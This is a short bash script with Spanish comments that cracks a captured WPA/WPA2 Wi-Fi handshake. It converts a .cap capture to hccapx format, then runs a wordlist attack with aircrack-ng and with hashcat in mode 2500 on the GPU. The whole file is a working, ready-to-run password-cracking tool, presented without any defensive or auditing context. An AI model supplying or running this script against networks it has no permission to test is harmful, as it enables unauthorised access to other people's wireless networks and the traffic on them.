#!/bin/bash

# crack_handshake.sh

CAPTURE_FILE=$1
WORDLIST=$2

if [ -z "$CAPTURE_FILE" ] || [ -z "$WORDLIST" ]; then
    echo "Uso: $0 <archivo.cap> <wordlist.txt>"
    exit 1
fi

# Convertir a formato hashcat si es necesario
if [[ $CAPTURE_FILE == *.cap ]]; then
    echo "[*] Convirtiendo a formato hccapx..."
    cap2hccapx.bin $CAPTURE_FILE /tmp/capture.hccapx
    HASH_FILE="/tmp/capture.hccapx"
else
    HASH_FILE=$CAPTURE_FILE
fi

# Opción A: Usar aircrack-ng
echo "[*] Intentando crackear con aircrack-ng..."
aircrack-ng -w $WORDLIST $CAPTURE_FILE

# Opción B: Usar hashcat (mucho más rápido con GPU)
# Modo 2500 = WPA/WPA2
echo "[*] Intentando crackear con hashcat (GPU)..."
hashcat -m 2500 -a 0 $HASH_FILE $WORDLIST --force